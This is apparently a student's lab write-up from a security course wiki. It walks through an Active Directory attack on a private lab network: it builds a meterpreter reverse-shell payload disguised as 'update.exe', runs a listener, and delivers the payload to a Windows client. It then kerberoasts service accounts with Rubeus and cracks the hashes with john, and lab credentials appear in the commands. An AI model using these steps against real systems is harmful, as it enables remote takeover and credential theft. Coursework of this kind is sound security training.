## [Module 13](https://github.com/sophialevasseur/SEC-335/wiki/Module-13)


# TASK 1: Lab Access & Tool Check

```
hostname -I
ping -c 2 -W 2 192.168.77.53
nc -z -v -w 3 192.168.77.53 88
nc -z -v -w 3 192.168.77.53 389
nc -z -v -w 3 192.168.77.53 445
```

<img width="386" height="405" alt="image" src="https://github.com/user-attachments/assets/a9a873ce-f0fc-46a7-aed3-e35f185b1ebe" />

***

### Create the file, then cat it for verification
```
cat > /tmp/krb5.conf << 'EOF'
[libdefaults]
    default_realm = WS08.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false
    rdns = false
    ticket_lifetime = 24h
    forwardable = true
[realms]
    WS08.LOCAL = {
        kdc = 192.168.77.53
        admin_server = 192.168.77.53
    }
[domain_realm]
    .ws08.local = WS08.LOCAL
    ws08.local = WS08.LOCAL
EOF
```

<img width="265" height="264" alt="image" src="https://github.com/user-attachments/assets/268ec570-04d5-47a9-8b20-67c159a73d42" />

***

### Windows access
* RDP from Kali into the Windows 11 client ws08-win11 (192.168.77.100):

```
xfreerdp /v:192.168.77.100 /u:docker /p:admin /cert:ignore
```

<img width="549" height="338" alt="image" src="https://github.com/user-attachments/assets/d208993a-88cb-4a83-b2fc-4fd8ee3d48bf" />

***

### Open powershell and verify user `whoami`

<img width="671" height="187" alt="image" src="https://github.com/user-attachments/assets/da838990-c67f-4af7-99f6-645432f7313e" />

***


# Task 2 - Foothold and Roast

### Initial Access: RAT
* Build the payload on KALI: 
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f exe -o update.exe
```

<img width="547" height="179" alt="image" src="https://github.com/user-attachments/assets/4890592d-3884-4d64-8aa3-6bee134c2325" />

***

* Start the listener KALI: 
```
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run -j'
```

<img width="898" height="160" alt="image" src="https://github.com/user-attachments/assets/be59e8ca-36d7-4ba3-b4e4-4da705375e8b" />

***

* open the http server KALI:
```
python3 -m http.server 8000
```

***

* On the RDP windows page, open a browser and search http://192.168.77.60:8080/update.exe, then download and run it to start your session:

<img width="555" height="190" alt="image" src="https://github.com/user-attachments/assets/2e57048d-1fcf-4570-8e3e-fab49bbd2310" />

*** 

* Verify new session with `sysinfo` and `getuid`: 

<img width="336" height="186" alt="image" src="https://github.com/user-attachments/assets/c0dc3349-81fb-46f6-bf5e-f99aeed3714b" />

***

# Kerboroasting
* In the RDP run: 
```
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap
```
<img width="728" height="344" alt="image" src="https://github.com/user-attachments/assets/4801226b-de0c-417e-8f08-54b7daf9767d" />

***

* I was originally not getting the hashes but then realized it was because kerberoast is a sensitive application and I needed to reset the time to be accutate. 
```
w32tm /config /manualpeerlist:"192.168.77.53" /syncfromflags:manual /update
net stop w32time
net start w32time
w32tm /resync /force
```
* Correct Hashes
<img width="575" height="278" alt="image" src="https://github.com/user-attachments/assets/220653d8-e774-4e45-8234-ebbff79ed806" />

***


### Cracking the Hashes
* Making the hashes readable
```
grep -oP '\$krb5tgs\$.*' /tmp/tgs.txt > /tmp/hashes.txt
```
<img width="471" height="370" alt="image" src="https://github.com/user-attachments/assets/86c3dd98-6b2c-4419-952b-0318b19af606" />

*** 

* Create pass.txt
```
cat > /tmp/pass.txt << 'EOF'
sunshine1!
chocolate1!
trustno1!
EOF
```
* On Kali, run john against the hash files.
```
john --wordlist=/tmp/pass.txt --format=krb5tgs /tmp/hashes.txt
john --show --format=krb5tgs /tmp/hashes.txt
```

<img width="316" height="80" alt="image" src="https://github.com/user-attachments/assets/07a88fa0-c772-4714-a388-63834c21c644" />

***









